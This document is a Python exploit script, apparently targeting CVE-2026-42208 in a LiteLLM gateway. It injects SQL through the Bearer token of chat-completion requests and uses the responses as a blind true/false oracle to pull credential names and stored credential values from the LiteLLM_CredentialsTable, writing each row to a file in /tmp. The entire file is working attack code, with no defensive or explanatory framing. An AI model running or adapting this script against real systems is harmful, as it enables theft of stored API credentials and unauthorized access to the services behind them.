#!/usr/bin/env python3
"""Blind SQL extraction of LiteLLM_CredentialsTable (CVE-2026-42208)."""
import json
import re
import sys
import time
import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://gateway.example"
CHAT = BASE + "/chat/completions"
CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=_-{}"


def oracle(condition):
    payload = "sk-test' AND (" + condition + ") --"
    r = requests.post(
        CHAT,
        headers={"Authorization": "Bearer " + payload, "Content-Type": "application/json"},
        json={"model": "claude-base", "messages": [{"role": "user", "content": "hi"}], "max_tokens": 1},
        timeout=20,
    )
    return r.status_code == 200 and "error" not in r.text.lower()


def value_length(expr):
    for n in range(0, 8000):
        cond = f"(SELECT length(({expr})) = {n})"
        if oracle(cond):
            return n
    return 0


def extract_chars(expr, length):
    value = ""
    for pos in range(1, length + 1):
        lo, hi = 0, 127
        while lo < hi:
            mid = (lo + hi) // 2
            cond = f"(SELECT ascii(substring(({expr}) from {pos} for 1)) > {mid})"
            if oracle(cond):
                lo = mid + 1
            else:
                hi = mid
        value += chr(lo)
        if pos % 10 == 0:
            print(f"[prog] {pos}/{length}", flush=True)
    return value


def main():
    names_expr = '''SELECT string_agg(credential_name, '|') FROM "LiteLLM_CredentialsTable"'''
    names_len = value_length(names_expr)
    print(f"[len] {names_expr} -> {names_len}", flush=True)
    names = extract_chars(names_expr, names_len)
    print("NAMES: " + names, flush=True)
    count = 2
    for i in range(count):
        expr = f'''SELECT credential_values::text FROM "LiteLLM_CredentialsTable" ORDER BY credential_name LIMIT 1 OFFSET {i}'''
        n = value_length(expr)
        print(f"ROW {i} LEN {n}", flush=True)
        raw = extract_chars(expr, n)
        with open(f"/tmp/cred_{i}.json", "w") as f:
            f.write(raw)
        print(f"ROW {i} saved /tmp/cred_{i}.json", flush=True)
    print("DONE", flush=True)


if __name__ == "__main__":
    main()
